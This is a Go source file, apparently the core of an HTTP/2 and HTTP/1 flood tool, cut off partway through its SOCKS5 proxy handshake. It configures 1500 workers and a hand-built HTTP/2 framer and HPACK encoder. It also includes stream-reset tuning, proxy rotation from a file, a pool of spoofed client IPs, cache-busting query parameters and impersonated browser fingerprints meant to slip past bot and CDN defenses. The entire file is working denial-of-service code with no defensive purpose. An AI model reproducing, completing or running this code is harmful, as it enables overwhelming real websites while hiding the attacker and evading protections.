package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"net/url"
	"os"
	"os/signal"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const (
	HAPUS          = "\033[0m"
	MERAH          = "\033[31m"
	IJO            = "\033[32m"
	PUTIH          = "\033[37m"
	CANDY          = "\033[91m"
	PUCAT          = "\033[38;5;203m"
	PUNYAMU        = "\033[38;5;204m"
	PUNYA_LU_PUCAT = "\033[38;5;218m"
	MASA_DEPAN_NYA = "\033[97m"
)

const (
	Workers     = 1500
	BatchSize   = 20
	MaxStreamID = 1<<31 - 1
	DialTimeout = 2 * time.Second
	MaxRetries  = 2

	MaxPendingQueue = 200
	DrainBufSize    = 16384

	OurInitialWindow int64 = 6291456
	ConnWindowSize   int64 = 0xFFFF + 0xEF0001

	InitialBatchTarget = 2
	SettingsWaitMs     = 50
	MaxInFlightTrack   = 512
	H1PipelineDepth    = 10
	RefusedChBufSize   = 1024
	RSTCalmBatchesThr  = 10
	FastJumpCalmThr    = 5
	PoolSize           = 100
	MaxBatchCap        = 256
)

var errConnClose = fmt.Errorf("connection close")

var (
	rpsSent  atomic.Int64
	rpsDone  atomic.Int64
	connPool chan *H2Conn
)

var greaseSettingsIDs = []uint16{
	0x0A0A, 0x1A1A, 0x2A2A, 0x3A3A, 0x4A4A, 0x5A5A,
	0x6A6A, 0x7A7A, 0x8A8A, 0x9A9A, 0xAAAA, 0xBABA,
	0xCACA, 0xDADA, 0xEAEA, 0xFAFA,
}

func pickGreaseSettings() uint16 {
	return greaseSettingsIDs[rand.IntN(len(greaseSettingsIDs))]
}

type BPF struct {
	UA                     string
	Accept                 string
	Lang                   string
	Encoding               string
	SecChUa                string
	SecChUaMov             string
	SecChUaPlat            string
	SecChUaFullVersionList string
	DNT                    string
	IsFirefox              bool
}

var PFS = []BPF{
	{
		UA:                     "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
		Accept:                 "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
		Lang:                   "en-US,en;q=0.9",
		Encoding:               "gzip, deflate, br, zstd",
		SecChUa:                `"Google Chrome";v="144", "Chromium";v="144", "Not(A:Brand";v="99"`,
		SecChUaFullVersionList: `"Google Chrome";v="144.0.7559.110", "Chromium";v="144.0.7559.110", "Not(A:Brand";v="99.0.0.0"`,
		SecChUaMov:             "?0",
		SecChUaPlat:            "Windows",
	},
	{
		UA:                     "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
		Accept:                 "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
		Lang:                   "en-US,en;q=0.9",
		Encoding:               "gzip, deflate, br, zstd",
		SecChUa:                `"Google Chrome";v="143", "Chromium";v="143", "Not(A:Brand";v="99"`,
		SecChUaFullVersionList: `"Google Chrome";v="143.0.7499.169", "Chromium";v="143.0.7499.169", "Not(A:Brand";v="99.0.0.0"`,
		SecChUaMov:             "?0",
		SecChUaPlat:            "macOS",
	},
	{
		UA:                     "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36 Edg/145.0.0.0",
		Accept:                 "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
		Lang:                   "en-US,en;q=0.9",
		Encoding:               "gzip, deflate, br, zstd",
		SecChUa:                `"Microsoft Edge";v="145", "Chromium";v="145", "Not(A:Brand";v="99"`,
		SecChUaFullVersionList: `"Microsoft Edge";v="145.0.3815.57", "Chromium";v="145.0.3815.57", "Not(A:Brand";v="99.0.0.0"`,
		SecChUaMov:             "?0",
		SecChUaPlat:            "Windows",
	},
	{
		UA:                     "Mozilla/5.0 (Linux; Android 15; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36",
		Accept:                 "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
		Lang:                   "en-US,en;q=0.9",
		Encoding:               "gzip, deflate, br, zstd",
		SecChUa:                `"Google Chrome";v="146", "Chromium";v="146", "Not(A:Brand";v="99"`,
		SecChUaFullVersionList: `"Google Chrome";v="146.0.7680.55", "Chromium";v="146.0.7680.55", "Not(A:Brand";v="99.0.0.0"`,
		SecChUaMov:             "?1",
		SecChUaPlat:            "Android",
	},
	{
		UA:        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
		Accept:    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
		Lang:      "en-US,en;q=0.9",
		Encoding:  "gzip, deflate, br, zstd",
		DNT:       "1",
		IsFirefox: true,
	},
}

var CBP = []string{"_", "cb", "rnd", "ts", "cache", "v", "ver", "t", "q", "s", "page", "id", "rand", "random"}

type headerItem struct {
	name, value string
}

type supportedHeaders struct {
	OriginalURL   bool
	ForwardedHost bool
	RequestID     bool
	CDNLoop       bool
	CFConnecting  bool
	TrueClientIP  bool
}

type originRefererPair struct {
	Origin  string
	Referer string
}

type probeConfig struct {
	MaxPath             int
	MaxHeader           int
	Supported           supportedHeaders
	HTTPVersion         string
	ValidUAs            []string
	ValidEncodings      []string
	ValidCache          []string
	ValidProfiles       []BPF
	ValidOriginReferers []originRefererPair
}

func contains(s []string, v string) bool {
	for _, x := range s {
		if x == v {
			return true
		}
	}
	return false
}

var proxyPool []*url.URL
var defaultProxyScheme = "http"
var sharedSessionCache = tls.NewLRUClientSessionCache(256)
var cachedIMSSince []string

var hpackStaticTable = [][2]string{
	{":authority", ""},
	{":method", "GET"},
	{":method", "POST"},
	{":path", "/"},
	{":path", "/index.html"},
	{":scheme", "http"},
	{":scheme", "https"},
	{":status", "200"},
	{":status", "204"},
	{":status", "206"},
	{":status", "304"},
	{":status", "400"},
	{":status", "404"},
	{":status", "500"},
	{"accept-charset", ""},
	{"accept-encoding", "gzip, deflate"},
	{"accept-language", ""},
	{"accept-ranges", ""},
	{"accept", ""},
	{"access-control-allow-origin", ""},
	{"age", ""},
	{"allow", ""},
	{"authorization", ""},
	{"cache-control", ""},
	{"content-disposition", ""},
	{"content-encoding", ""},
	{"content-language", ""},
	{"content-length", ""},
	{"content-location", ""},
	{"content-range", ""},
	{"content-type", ""},
	{"cookie", ""},
	{"date", ""},
	{"etag", ""},
	{"expect", ""},
	{"expires", ""},
	{"from", ""},
	{"host", ""},
	{"if-match", ""},
	{"if-modified-since", ""},
	{"if-none-match", ""},
	{"if-range", ""},
	{"if-unmodified-since", ""},
	{"last-modified", ""},
	{"link", ""},
	{"location", ""},
	{"max-forwards", ""},
	{"proxy-authenticate", ""},
	{"proxy-authorization", ""},
	{"range", ""},
	{"referer", ""},
	{"refresh", ""},
	{"retry-after", ""},
	{"server", ""},
	{"set-cookie", ""},
	{"strict-transport-security", ""},
	{"transfer-encoding", ""},
	{"user-agent", ""},
	{"vary", ""},
	{"via", ""},
	{"www-authenticate", ""},
}

type hpKey struct {
	name, value string
}

var hpackStaticExact map[hpKey]int
var hpackStaticName map[string]int

var rstPoolStr string
var fakeIPPool []string
var huffPrecomputed map[string][]byte

func init() {
	runtime.GOMAXPROCS(runtime.NumCPU())

	hpackStaticExact = make(map[hpKey]int, len(hpackStaticTable))
	hpackStaticName = make(map[string]int, len(hpackStaticTable))
	for i, e := range hpackStaticTable {
		key := hpKey{e[0], e[1]}
		if _, ok := hpackStaticExact[key]; !ok {
			hpackStaticExact[key] = i + 1
		}
		if _, ok := hpackStaticName[e[0]]; !ok {
			hpackStaticName[e[0]] = i + 1
		}
	}

	now := time.Now()
	cachedIMSSince = make([]string, 365)
	for i := 1; i <= 365; i++ {
		cachedIMSSince[i-1] = now.AddDate(0, 0, -i).Format(time.RFC1123)
	}

	initRSTPool()
	initFakeIPPool()
	initHuffCache()
}

func initRSTPool() {
	const poolLen = 1 << 16
	const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	r := rand.New(rand.NewPCG(0x1234, 0x5678))
	b := make([]byte, poolLen)
	for i := range b {
		b[i] = chars[r.IntN(len(chars))]
	}
	rstPoolStr = string(b)
}

func initFakeIPPool() {
	const poolSize = 256
	r := rand.New(rand.NewPCG(0x9abc, 0xdef0))
	fakeIPPool = make([]string, poolSize)
	for i := range fakeIPPool {
		fakeIPPool[i] = generateFakeIP(r)
	}
}

func generateFakeIP(rng *rand.Rand) string {
	var b [16]byte
	n := 0
	for i := 0; i < 4; i++ {
		if i > 0 {
			b[n] = '.'
			n++
		}
		v := rng.IntN(256)
		if v >= 100 {
			b[n] = byte('0' + v/100)
			n++
			b[n] = byte('0' + (v/10)%10)
			n++
			b[n] = byte('0' + v%10)
			n++
		} else if v >= 10 {
			b[n] = byte('0' + v/10)
			n++
			b[n] = byte('0' + v%10)
			n++
		} else {
			b[n] = byte('0' + v)
			n++
		}
	}
	return string(b[:n])
}

func initHuffCache() {
	huffPrecomputed = make(map[string][]byte, 64)
	for _, p := range PFS {
		vals := []string{p.UA, p.Accept, p.Lang, p.Encoding, p.SecChUa, p.SecChUaMov, p.SecChUaPlat, p.SecChUaFullVersionList, p.DNT}
		for _, v := range vals {
			if v != "" {
				if _, ok := huffPrecomputed[v]; !ok {
					huffPrecomputed[v] = huffmanEncode(v)
				}
			}
		}
	}
	extra := []string{
		"no-cache", "no-store", "max-age=0", "must-revalidate",
		"bytes=0-", "trailers",
		"gzip, deflate, br, zstd", "gzip, deflate, br", "gzip, deflate", "gzip", "br", "identity",
		"no-cors", "cors", "navigate", "empty", "document",
		"?0", "?1", "same-origin", "cross-site", "none",
		"Windows", "macOS", "Android",
		"cloudflare",
		"GET", "HEAD",
		"/",
	}
	for _, v := range extra {
		if _, ok := huffPrecomputed[v]; !ok {
			huffPrecomputed[v] = huffmanEncode(v)
		}
	}
}

func closeOnCancel(ctx context.Context, c io.Closer) func() {
	done := make(chan struct{})
	var wg sync.WaitGroup
	var once sync.Once
	wg.Add(1)
	go func() {
		defer wg.Done()
		select {
		case <-ctx.Done():
			c.Close()
		case <-done:
		}
	}()
	return func() {
		once.Do(func() {
			close(done)
			wg.Wait()
		})
	}
}

func loadProxies() {
	file, err := os.Open("proxy.txt")
	if err != nil {
		return
	}
	defer file.Close()
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if !strings.Contains(line, "://") {
			line = defaultProxyScheme + "://" + line
		}
		u, err := url.Parse(line)
		if err != nil || u.Host == "" {
			continue
		}
		switch strings.ToLower(u.Scheme) {
		case "http", "https", "socks5", "socks5h":
			proxyPool = append(proxyPool, u)
		}
	}
}

func pickProxy(rng *rand.Rand) *url.URL {
	if len(proxyPool) == 0 {
		return nil
	}
	return proxyPool[rng.IntN(len(proxyPool))]
}

func pickProxyGlobal() *url.URL {
	if len(proxyPool) == 0 {
		return nil
	}
	return proxyPool[rand.IntN(len(proxyPool))]
}

func RST(rng *rand.Rand, length int) string {
	if length <= 0 {
		return ""
	}
	if length >= len(rstPoolStr) {
		const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
		b := make([]byte, length)
		for i := range b {
			b[i] = chars[rng.IntN(len(chars))]
		}
		return string(b)
	}
	off := rng.IntN(len(rstPoolStr) - length)
	return rstPoolStr[off : off+length]
}

func fakeIP(rng *rand.Rand) string {
	return fakeIPPool[rng.IntN(len(fakeIPPool))]
}

type huffCode struct {
	code uint32
	bits uint8
}

var huffmanTable = [257]huffCode{
	{0x1ff8, 13}, {0x7fffd8, 23}, {0xfffffe2, 28}, {0xfffffe3, 28},
	{0xfffffe4, 28}, {0xfffffe5, 28}, {0xfffffe6, 28}, {0xfffffe7, 28},
	{0xfffffe8, 28}, {0xffffea, 24}, {0x3ffffffc, 30}, {0xfffffe9, 28},
	{0xfffffea, 28}, {0x3ffffffd, 30}, {0xfffffeb, 28}, {0xfffffec, 28},
	{0xfffffed, 28}, {0xfffffee, 28}, {0xfffffef, 28}, {0xffffff0, 28},
	{0xffffff1, 28}, {0xffffff2, 28}, {0x3ffffffe, 30}, {0xffffff3, 28},
	{0xffffff4, 28}, {0xffffff5, 28}, {0xffffff6, 28}, {0xffffff7, 28},
	{0xffffff8, 28}, {0xffffff9, 28}, {0xffffffa, 28}, {0xffffffb, 28},
	{0x14, 6}, {0x3f8, 10}, {0x3f9, 10}, {0xffa, 12},
	{0x1ff9, 13}, {0x15, 6}, {0xf8, 8}, {0x7fa, 11},
	{0x3fa, 10}, {0x3fb, 10}, {0xf9, 8}, {0x7fb, 11},
	{0xfa, 8}, {0x16, 6}, {0x17, 6}, {0x18, 6},
	{0x0, 5}, {0x1, 5}, {0x2, 5}, {0x19, 6},
	{0x1a, 6}, {0x1b, 6}, {0x1c, 6}, {0x1d, 6},
	{0x1e, 6}, {0x1f, 6}, {0x5c, 7}, {0xfb, 8},
	{0x7ffc, 15}, {0x20, 6}, {0xffb, 12}, {0x3fc, 10},
	{0x1ffa, 13}, {0x21, 6}, {0x5d, 7}, {0x5e, 7},
	{0x5f, 7}, {0x60, 7}, {0x61, 7}, {0x62, 7},
	{0x63, 7}, {0x64, 7}, {0x65, 7}, {0x66, 7},
	{0x67, 7}, {0x68, 7}, {0x69, 7}, {0x6a, 7},
	{0x6b, 7}, {0x6c, 7}, {0x6d, 7}, {0x6e, 7},
	{0x6f, 7}, {0x70, 7}, {0x71, 7}, {0x72, 7},
	{0xfc, 8}, {0x73, 7}, {0xfd, 8}, {0x1ffb, 13},
	{0x7fff0, 19}, {0x1ffc, 13}, {0x3ffc, 14}, {0x22, 6},
	{0x7ffd, 15}, {0x3, 5}, {0x23, 6}, {0x4, 5},
	{0x24, 6}, {0x5, 5}, {0x25, 6}, {0x26, 6},
	{0x27, 6}, {0x6, 5}, {0x74, 7}, {0x75, 7},
	{0x28, 6}, {0x29, 6}, {0x2a, 6}, {0x7, 5},
	{0x2b, 6}, {0x76, 7}, {0x2c, 6}, {0x8, 5},
	{0x9, 5}, {0x2d, 6}, {0x77, 7}, {0x78, 7},
	{0x79, 7}, {0x7a, 7}, {0x7b, 7}, {0x7ffe, 15},
	{0x7fc, 11}, {0x3ffd, 14}, {0x1ffd, 13}, {0xffffffc, 28},
	{0xfffe6, 20}, {0x3fffd2, 22}, {0xfffe7, 20}, {0xfffe8, 20},
	{0x3fffd3, 22}, {0x3fffd4, 22}, {0x3fffd5, 22}, {0x7fffd9, 23},
	{0x3fffd6, 22}, {0x7fffda, 23}, {0x7fffdb, 23}, {0x7fffdc, 23},
	{0x7fffdd, 23}, {0x7fffde, 23}, {0xffffeb, 24}, {0x7fffdf, 23},
	{0xffffec, 24}, {0xffffed, 24}, {0x3fffd7, 22}, {0x7fffe0, 23},
	{0xffffee, 24}, {0x7fffe1, 23}, {0x7fffe2, 23}, {0x7fffe3, 23},
	{0x7fffe4, 23}, {0x1fffdc, 21}, {0x3fffd8, 22}, {0x7fffe5, 23},
	{0x3fffd9, 22}, {0x7fffe6, 23}, {0x7fffe7, 23}, {0xffffef, 24},
	{0x3fffda, 22}, {0x1fffdd, 21}, {0xfffe9, 20}, {0x3fffdb, 22},
	{0x3fffdc, 22}, {0x7fffe8, 23}, {0x7fffe9, 23}, {0x1fffde, 21},
	{0x7fffea, 23}, {0x3fffdd, 22}, {0x3fffde, 22}, {0xfffff0, 24},
	{0x1fffdf, 21}, {0x3fffdf, 22}, {0x7fffeb, 23}, {0x7fffec, 23},
	{0x1fffe0, 21}, {0x1fffe1, 21}, {0x3fffe0, 22}, {0x1fffe2, 21},
	{0x7fffed, 23}, {0x3fffe1, 22}, {0x7fffee, 23}, {0x7fffef, 23},
	{0xfffea, 20}, {0x3fffe2, 22}, {0x3fffe3, 22}, {0x3fffe4, 22},
	{0x7ffff0, 23}, {0x3fffe5, 22}, {0x3fffe6, 22}, {0x7ffff1, 23},
	{0x3ffffe0, 26}, {0x3ffffe1, 26}, {0xfffeb, 20}, {0x7fff1, 19},
	{0x3fffe7, 22}, {0x7ffff2, 23}, {0x3fffe8, 22}, {0x1ffffec, 25},
	{0x3ffffe2, 26}, {0x3ffffe3, 26}, {0x3ffffe4, 26}, {0x7ffffde, 27},
	{0x7ffffdf, 27}, {0x3ffffe5, 26}, {0xfffff1, 24}, {0x1ffffed, 25},
	{0x7fff2, 19}, {0x1fffe3, 21}, {0x3ffffe6, 26}, {0x7ffffe0, 27},
	{0x7ffffe1, 27}, {0x3ffffe7, 26}, {0x7ffffe2, 27}, {0xfffff2, 24},
	{0x1fffe4, 21}, {0x1fffe5, 21}, {0x3ffffe8, 26}, {0x3ffffe9, 26},
	{0xffffffd, 28}, {0x7ffffe3, 27}, {0x7ffffe4, 27}, {0x7ffffe5, 27},
	{0xfffec, 20}, {0xfffff3, 24}, {0xfffed, 20}, {0x1fffe6, 21},
	{0x3fffe9, 22}, {0x1fffe7, 21}, {0x1fffe8, 21}, {0x7ffff3, 23},
	{0x3fffea, 22}, {0x3fffeb, 22}, {0x1ffffee, 25}, {0x1ffffef, 25},
	{0xfffff4, 24}, {0xfffff5, 24}, {0x3ffffea, 26}, {0x7ffff4, 23},
	{0x3ffffeb, 26}, {0x7ffffe6, 27}, {0x3ffffec, 26}, {0x3ffffed, 26},
	{0x7ffffe7, 27}, {0x7ffffe8, 27}, {0x7ffffe9, 27}, {0x7ffffea, 27},
	{0x7ffffeb, 27}, {0xffffffe, 28}, {0x7ffffec, 27}, {0x7ffffed, 27},
	{0x7ffffee, 27}, {0x7ffffef, 27}, {0x7fffff0, 27}, {0x3ffffee, 26},
	{0x3fffffff, 30},
}

func huffmanEncode(s string) []byte {
	out := make([]byte, 0, len(s))
	var bits uint64
	var nbits uint
	for i := 0; i < len(s); i++ {
		h := huffmanTable[s[i]]
		bits = (bits << h.bits) | uint64(h.code)
		nbits += uint(h.bits)
		for nbits >= 8 {
			nbits -= 8
			out = append(out, byte(bits>>nbits))
		}
	}
	if nbits > 0 {
		pad := 8 - nbits
		bits = (bits << pad) | ((uint64(1) << pad) - 1)
		out = append(out, byte(bits))
	}
	return out
}

type HpackEncoder struct {
	dynBuf                 [][2]string
	dynHead                int
	dynSize                int
	maxSize                atomic.Int32
	pendingTableSizeUpdate atomic.Bool
	dynExact               map[hpKey]int
}

func NewHpackEncoder() *HpackEncoder {
	e := &HpackEncoder{
		dynBuf:   make([][2]string, 0, 128),
		dynExact: make(map[hpKey]int, 64),
	}
	e.maxSize.Store(4096)
	return e
}

func encodeVarInt(v int, buf *bytes.Buffer) {
	for v >= 128 {
		buf.WriteByte(byte((v & 0x7f) | 0x80))
		v >>= 7
	}
	buf.WriteByte(byte(v))
}

func (e *HpackEncoder) encodeString(s string, buf *bytes.Buffer) {
	if pre, ok := huffPrecomputed[s]; ok {
		if len(pre) < len(s) {
			length := len(pre)
			if length < 127 {
				buf.WriteByte(0x80 | byte(length))
			} else {
				buf.WriteByte(0xFF)
				encodeVarInt(length-127, buf)
			}
			buf.Write(pre)
			return
		}
	}
	huff := huffmanEncode(s)
	if len(huff) < len(s) {
		length := len(huff)
		if length < 127 {
			buf.WriteByte(0x80 | byte(length))
		} else {
			buf.WriteByte(0xFF)
			encodeVarInt(length-127, buf)
		}
		buf.Write(huff)
		return
	}
	length := len(s)
	if length < 127 {
		buf.WriteByte(byte(length))
	} else {
		buf.WriteByte(0x7F)
		encodeVarInt(length-127, buf)
	}
	buf.WriteString(s)
}

func (e *HpackEncoder) findDynExact(name, value string) int {
	p, ok := e.dynExact[hpKey{name, value}]
	if !ok || p < e.dynHead {
		return 0
	}
	return 61 + len(e.dynBuf) - p
}

func (e *HpackEncoder) findDynName(name string) int {
	for i := len(e.dynBuf) - 1; i >= e.dynHead; i-- {
		if e.dynBuf[i][0] == name {
			return 61 + len(e.dynBuf) - i
		}
	}
	return 0
}

func (e *HpackEncoder) findStaticExact(name, value string) int {
	return hpackStaticExact[hpKey{name, value}]
}

func (e *HpackEncoder) findStaticName(name string) int {
	return hpackStaticName[name]
}

func (e *HpackEncoder) addDyn(name, value string) {
	maxSize := int(e.maxSize.Load())
	if maxSize <= 0 {
		return
	}
	sz := len(name) + len(value) + 32
	if sz > maxSize {
		return
	}
	for e.dynSize+sz > maxSize && e.dynHead < len(e.dynBuf) {
		old := e.dynBuf[e.dynHead]
		oldKey := hpKey{old[0], old[1]}
		if idx, ok := e.dynExact[oldKey]; ok && idx == e.dynHead {
			delete(e.dynExact, oldKey)
		}
		e.dynHead++
		e.dynSize -= len(old[0]) + len(old[1]) + 32
	}
	if len(e.dynBuf) >= 256 && e.dynHead > 0 {
		n := copy(e.dynBuf, e.dynBuf[e.dynHead:])
		e.dynBuf = e.dynBuf[:n]
		e.dynHead = 0
		e.dynExact = make(map[hpKey]int, n)
		for i := 0; i < n; i++ {
			e.dynExact[hpKey{e.dynBuf[i][0], e.dynBuf[i][1]}] = i
		}
	}
	e.dynBuf = append(e.dynBuf, [2]string{name, value})
	e.dynExact[hpKey{name, value}] = len(e.dynBuf) - 1
	e.dynSize += sz
}

func (e *HpackEncoder) shouldIndex(name, value string) bool {
	if e.maxSize.Load() <= 0 {
		return false
	}
	switch name {
	case "if-none-match":
		return false
	case ":path":
		return len(value) < 32
	}
	return true
}

func (e *HpackEncoder) shouldNeverIndex(name string) bool {
	switch name {
	case "authorization":
		return true
	}
	return false
}

func (e *HpackEncoder) emitTableSizeUpdate(buf *bytes.Buffer) {
	if !e.pendingTableSizeUpdate.Swap(false) {
		return
	}
	size := int(e.maxSize.Load())
	if size < 31 {
		buf.WriteByte(0x20 | byte(size))
	} else {
		buf.WriteByte(0x3F)
		encodeVarInt(size-31, buf)
	}
}

func encodeIndexed(idx int, buf *bytes.Buffer) {
	if idx < 127 {
		buf.WriteByte(0x80 | byte(idx))
	} else {
		buf.WriteByte(0xFF)
		encodeVarInt(idx-127, buf)
	}
}

func (e *HpackEncoder) EncodeHeader(name, value string, buf *bytes.Buffer) {
	if idx := e.findDynExact(name, value); idx > 0 {
		encodeIndexed(idx, buf)
		return
	}
	if idx := e.findStaticExact(name, value); idx > 0 {
		encodeIndexed(idx, buf)
		return
	}

	nameIdx := e.findStaticName(name)
	if nameIdx == 0 {
		nameIdx = e.findDynName(name)
	}

	if e.shouldNeverIndex(name) {
		if nameIdx > 0 && nameIdx < 15 {
			buf.WriteByte(0x10 | byte(nameIdx))
		} else if nameIdx > 0 {
			buf.WriteByte(0x1F)
			encodeVarInt(nameIdx-15, buf)
		} else {
			buf.WriteByte(0x10)
			e.encodeString(name, buf)
		}
		e.encodeString(value, buf)
		return
	}

	if e.shouldIndex(name, value) {
		if nameIdx > 0 && nameIdx < 63 {
			buf.WriteByte(0x40 | byte(nameIdx))
		} else if nameIdx > 0 {
			buf.WriteByte(0x7F)
			encodeVarInt(nameIdx-63, buf)
		} else {
			buf.WriteByte(0x40)
			e.encodeString(name, buf)
		}
		e.encodeString(value, buf)
		e.addDyn(name, value)
	} else {
		if nameIdx > 0 && nameIdx < 15 {
			buf.WriteByte(byte(nameIdx))
		} else if nameIdx > 0 {
			buf.WriteByte(0x0F)
			encodeVarInt(nameIdx-15, buf)
		} else {
			buf.WriteByte(0x00)
			e.encodeString(name, buf)
		}
		e.encodeString(value, buf)
	}
}

func (e *HpackEncoder) EncodeHeaders(headers []headerItem, buf *bytes.Buffer) {
	e.emitTableSizeUpdate(buf)
	for _, h := range headers {
		e.EncodeHeader(h.name, h.value, buf)
	}
}

var preface = []byte("PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
var settingsAck = []byte{0x00, 0x00, 0x00, 0x04, 0x01, 0x00, 0x00, 0x00, 0x00}

func buildSettings(pairs [][2]uint32) []byte {
	length := len(pairs) * 6
	buf := make([]byte, 0, 9+length)
	buf = append(buf,
		byte(length>>16), byte(length>>8), byte(length),
		0x04, 0x00, 0x00, 0x00, 0x00, 0x00,
	)
	for _, kv := range pairs {
		buf = append(buf,
			byte(kv[0]>>8), byte(kv[0]),
			byte(kv[1]>>24), byte(kv[1]>>16), byte(kv[1]>>8), byte(kv[1]),
		)
	}
	return buf
}

func buildInitialSettings() []byte {
	pairs := [][2]uint32{
		{0x01, 65536},
		{0x02, 0},
		{0x04, 6291456},
		{0x06, 262144},
		{0x03, 1000},
		{0x05, 16384},
		{uint32(pickGreaseSettings()), 0},
	}
	return buildSettings(pairs)
}

func buildWindowUpdate(streamID, increment uint32) []byte {
	var buf [13]byte
	binary.BigEndian.PutUint32(buf[0:4], uint32(4)<<8|0x08)
	buf[4] = 0x00
	binary.BigEndian.PutUint32(buf[5:9], streamID)
	binary.BigEndian.PutUint32(buf[9:13], increment)
	return buf[:]
}

var connWindowUpdate = buildWindowUpdate(0, 0xEF0001)

func buildHeadersFrame(streamID uint32, payload []byte, buf *bytes.Buffer) {
	var hdr [9]byte
	n := uint32(len(payload))
	hdr[0] = byte(n >> 16)
	hdr[1] = byte(n >> 8)
	hdr[2] = byte(n)
	hdr[3] = 0x01
	hdr[4] = 0x05
	hdr[5] = byte(streamID >> 24 & 0x7f)
	hdr[6] = byte(streamID >> 16)
	hdr[7] = byte(streamID >> 8)
	hdr[8] = byte(streamID)
	buf.Write(hdr[:])
	buf.Write(payload)
}

func buildHeadersFrameSafe(streamID uint32, payload []byte, buf *bytes.Buffer, maxFrameSize uint32) {
	if maxFrameSize == 0 || maxFrameSize > 16777215 {
		maxFrameSize = 16384
	}
	if uint32(len(payload)) <= maxFrameSize {
		buildHeadersFrame(streamID, payload, buf)
		return
	}

	offset := 0
	first := true
	for offset < len(payload) {
		end := offset + int(maxFrameSize)
		if end > len(payload) {
			end = len(payload)
		}
		chunk := payload[offset:end]
		isLast := end == len(payload)

		var hdr [9]byte
		n := uint32(len(chunk))
		hdr[0] = byte(n >> 16)
		hdr[1] = byte(n >> 8)
		hdr[2] = byte(n)
		if first {
			hdr[3] = 0x01
			flags := byte(0x01)
			if isLast {
				flags |= 0x04
			}
			hdr[4] = flags
		} else {
			hdr[3] = 0x09
			flags := byte(0)
			if isLast {
				flags |= 0x04
			}
			hdr[4] = flags
		}
		hdr[5] = byte(streamID >> 24 & 0x7f)
		hdr[6] = byte(streamID >> 16)
		hdr[7] = byte(streamID >> 8)
		hdr[8] = byte(streamID)
		buf.Write(hdr[:])
		buf.Write(chunk)

		offset = end
		first = false
	}
}

type bufferedConn struct {
	net.Conn
	reader *bufio.Reader
}

func (b *bufferedConn) Read(p []byte) (int, error) { return b.reader.Read(p) }

func dialProxyContext(ctx context.Context, proxy *url.URL, targetHost, targetPort string) (net.Conn, error) {
	proxyHost := proxy.Hostname()
	proxyPort := proxy.Port()
	scheme := strings.ToLower(proxy.Scheme)
	if proxyPort == "" {
		switch scheme {
		case "https":
			proxyPort = "443"
		case "socks5", "socks5h":
			proxyPort = "1080"
		default:
			proxyPort = "8080"
		}
	}
	proxyAddr := net.JoinHostPort(proxyHost, proxyPort)
	dialer := net.Dialer{Timeout: DialTimeout}
	raw, err := dialer.DialContext(ctx, "tcp", proxyAddr)
	if err != nil {
		return nil, err
	}
	if tcp, ok := raw.(*net.TCPConn); ok {
		tcp.SetNoDelay(true)
	}

	disarm := closeOnCancel(ctx, raw)
	defer disarm()

	raw.SetDeadline(time.Now().Add(4 * time.Second))

	if scheme == "socks5" || scheme == "socks5h" {
		if err := socks5Handshake(raw, targetHost, targetPort, proxy); err != nil {
			raw.Close()
			return nil, err
		}
		raw.SetDeadline(time.Time{})
		return raw, nil
	}

	var conn net.Conn = raw
	if scheme == "https" {
		tlsCfg := &tls.Config{
			InsecureSkipVerify: true,
			ServerName:         proxyHost,
			MinVersion:         tls.VersionTLS12,
			MaxVersion:         tls.VersionTLS13,
		}
		tlsConn := tls.Client(raw, tlsCfg)
		if err := tlsConn.HandshakeContext(ctx); err != nil {
			raw.Close()
			return nil, err
		}
		conn = tlsConn
	}

	var auth string
	if proxy.User != nil {
		user := proxy.User.Username()
		pass, _ := proxy.User.Password()
		creds := base64.StdEncoding.EncodeToString([]byte(user + ":" + pass))
		auth = "Proxy-Authorization: Basic " + creds + "\r\n"
	}

	connectReq := fmt.Sprintf("CONNECT %s:%s HTTP/1.1\r\nHost: %s:%s\r\n%s\r\n",
		targetHost, targetPort, targetHost, targetPort, auth)
	if _, err := conn.Write([]byte(connectReq)); err != nil {
		conn.Close()
		return nil, err
	}

	reader := bufio.NewReader(conn)
	statusLine, err := reader.ReadString('\n')
	if err != nil {
		conn.Close()
		return nil, err
	}
	trimmed := strings.TrimSpace(statusLine)
	parts := strings.SplitN(trimmed, " ", 3)
	if len(parts) < 2 || parts[1] != "200" {
		conn.Close()
		return nil, fmt.Errorf("proxy CONNECT failed: %s", trimmed)
	}
	for {
		h, err := reader.ReadString('\n')
		if err != nil {
			conn.Close()
			return nil, err
		}
		if h == "\r\n" || h == "\n" {
			break
		}
	}
	conn.SetDeadline(time.Time{})

	if reader.Buffered() > 0 {
		return &bufferedConn{Conn: conn, reader: reader}, nil
	}
	return conn, nil
}

func socks5Handshake(conn net.Conn, host, port string, proxyURL *url.URL) error {
	var user, pass string
	hasAuth := false
	if proxyURL.User != nil {
		user = proxyURL.User.Username()
